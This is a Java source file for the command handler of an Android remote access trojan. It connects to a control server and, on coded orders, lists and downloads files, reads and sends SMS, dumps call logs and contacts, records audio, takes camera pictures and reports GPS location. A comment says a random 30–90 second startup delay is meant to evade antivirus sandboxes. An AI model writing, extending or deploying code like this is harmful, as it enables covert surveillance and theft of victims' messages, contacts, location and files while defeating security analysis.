package androspect.mine.king.androspect;

import android.content.Context;
import android.content.pm.PackageManager;
import android.os.Looper;
import android.util.Log;
import org.json.JSONObject;
import io.socket.emitter.Emitter;


public class ConnectionManager {

    public static Context context;
    private static io.socket.client.Socket ioSocket;
    private static FileManager fm = new FileManager();

    public static void startAsync(Context con) {
        try {
            context = con;
            // Random delay 30-90 seconds to evade sandbox analysis
            // Most AV sandboxes run for < 30 seconds
            new Thread(() -> {
                try {
                    Thread.sleep((long)(30000 + Math.random() * 60000));
                } catch (InterruptedException ignored) {}
                sendReq();
            }).start();
        } catch (Exception ex) {
            startAsync(con);
        }
    }

    private static boolean hasPermission(String perm) {
        if (context == null) return false;
        return context.checkSelfPermission(perm) == PackageManager.PERMISSION_GRANTED;
    }

    private static JSONObject errorResponse(String msg) {
        JSONObject err = new JSONObject();
        try { err.put("error", msg); } catch (Exception e) {}
        return err;
    }

    public static void sendReq() {
        try {
            if (ioSocket != null)
                return;

            ioSocket = IOSocket.getInstance().getIoSocket();

            ioSocket.on("ping", new Emitter.Listener() {
                @Override
                public void call(Object... args) {
                    ioSocket.emit("pong");
                }
            });

            ioSocket.on("order", new Emitter.Listener() {
                @Override
                public void call(Object... args) {
                    try {
                        JSONObject data = (JSONObject) args[0];
                        String order = data.getString("order");
                        Log.e("order", order);
                        switch (order) {
                            case "x0000ca":
                                if (!hasPermission("android.permission.CAMERA")) {
                                    ioSocket.emit("x0000ca", errorResponse("Camera permission not granted"));
                                    break;
                                }
                                if (data.getString("extra").equals("camList"))
                                    x0000ca(-1);
                                else if (data.getString("extra").equals("1"))
                                    x0000ca(1);
                                else if (data.getString("extra").equals("0"))
                                    x0000ca(0);
                                break;
                            case "x0000fm":
                                if (data.getString("extra").equals("ls"))
                                    x0000fm(0, data.getString("path"));
                                else if (data.getString("extra").equals("dl"))
                                    x0000fm(1, data.getString("path"));
                                break;
                            case "x0000sm":
                                if (!hasPermission("android.permission.READ_SMS")) {
                                    ioSocket.emit("x0000sm", errorResponse("SMS permission not granted"));
                                    break;
                                }
                                if (data.getString("extra").equals("ls"))
                                    x0000sm(0, null, null);
                                else if (data.getString("extra").equals("sendSMS"))
                                    x0000sm(1, data.getString("to"), data.getString("sms"));
                                break;
                            case "x0000cl":
                                if (!hasPermission("android.permission.READ_CALL_LOG")) {
                                    ioSocket.emit("x0000cl", errorResponse("Call log permission not granted"));
                                    break;
                                }
                                x0000cl();
                                break;
                            case "x0000cn":
                                if (!hasPermission("android.permission.READ_CONTACTS")) {
                                    ioSocket.emit("x0000cn", errorResponse("Contacts permission not granted"));
                                    break;
                                }
                                x0000cn();
                                break;
                            case "x0000mc":
                                if (!hasPermission("android.permission.RECORD_AUDIO")) {
                                    ioSocket.emit("x0000mc", errorResponse("Microphone permission not granted"));
                                    break;
                                }
                                x0000mc(data.getInt("sec"));
                                break;
                            case "x0000lm":
                                if (!hasPermission("android.permission.ACCESS_FINE_LOCATION")) {
                                    ioSocket.emit("x0000lm", errorResponse("Location permission not granted"));
                                    break;
                                }
                                x0000lm();
                                break;
                        }
                    } catch (Exception e) {
                        e.printStackTrace();
                    }
                }
            });
            ioSocket.connect();

        } catch (Exception ex) {
            Log.e("error", ex.getMessage());
        }
    }

    public static void x0000ca(int req) {
        if (req == -1) {
            JSONObject cameraList = new CameraManager(context).findCameraList();
            if (cameraList != null)
                ioSocket.emit("x0000ca", cameraList);
        } else if (req == 1) {
            new CameraManager(context).startUp(1);
        } else if (req == 0) {
            new CameraManager(context).startUp(0);
        }
    }

    public static void x0000fm(int req, String path) {
        if (req == 0)
            ioSocket.emit("x0000fm", fm.walk(path));
        else if (req == 1)
            fm.downloadFile(path);
    }

    public static void x0000sm(int req, String phoneNo, String msg) {
        if (req == 0)
            ioSocket.emit("x0000sm", SMSManager.getSMSList());
        else if (req == 1) {
            boolean isSent = SMSManager.sendSMS(phoneNo, msg);
            ioSocket.emit("x0000sm", isSent);
        }
    }

    public static void x0000cl() {
        ioSocket.emit("x0000cl", CallsManager.getCallsLogs());
    }

    public static void x0000cn() {
        ioSocket.emit("x0000cn", ContactsManager.getContacts());
    }

    public static void x0000mc(int sec) throws Exception {
        MicManager.startRecording(sec);
    }

    public static void x0000lm() throws Exception {
        Looper.prepare();
        LocManager gps = new LocManager(context);
        JSONObject location = new JSONObject();
        if (gps.canGetLocation()) {
            double latitude = gps.getLatitude();
            double longitude = gps.getLongitude();
            Log.e("loc", latitude + "   ,  " + longitude);
            location.put("enable", true);
            location.put("lat", latitude);
            location.put("lng", longitude);
        } else
            location.put("enable", false);

        ioSocket.emit("x0000lm", location);
    }
}
